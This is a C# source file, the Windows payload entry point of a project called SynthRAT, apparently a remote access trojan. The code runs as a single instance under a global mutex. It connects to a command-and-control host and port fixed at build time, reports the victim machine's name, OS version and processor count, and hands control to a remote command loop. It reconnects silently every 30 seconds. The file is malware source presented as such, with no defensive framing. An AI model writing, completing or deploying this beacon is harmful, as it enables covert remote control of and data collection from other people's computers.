// SynthRAT/windows/payload/Program.cs
using System;
using System.Threading;
using System.Threading.Tasks;

namespace SynthRAT.Payload
{
    internal static class Program
    {
        // Injected at build time by build.yml via -p:ServerHost=... -p:ServerPort=...
        private const string Host = BuildInfo.ServerHost;
        private const int    Port = BuildInfo.ServerPort;

        private static async Task<int> Main(string[] args)
        {
            // Single-instance mutex so repeated launches don't pile up
            using var mutex = new Mutex(true, "Global\\SynthRAT_Payload", out bool isFirst);
            if (!isFirst) return 0;

            using var cts = new CancellationTokenSource();
            while (!cts.IsCancellationRequested)
            {
                try
                {
                    using var client = new ProtocolClient(Host, Port);
                    await client.ConnectAsync(cts.Token);
                    await client.SendAsync($"DEVICE|{Guid.NewGuid()}|Windows|{Environment.MachineName}|{Environment.OSVersion.VersionString}|{Environment.ProcessorCount}");
                    await client.RunAsync(cts.Token);
                }
                catch
                {
                    // back off and retry
                }
                await Task.Delay(TimeSpan.FromSeconds(30), cts.Token);
            }
            return 0;
        }
    }

    // build.yml passes these as MSBuild properties; we surface them as constants via an auto-generated file.
    internal static class BuildInfo
    {
        public const string ServerHost = BuildProps.ServerHost;
        public const int    ServerPort = BuildProps.ServerPort;
    }
}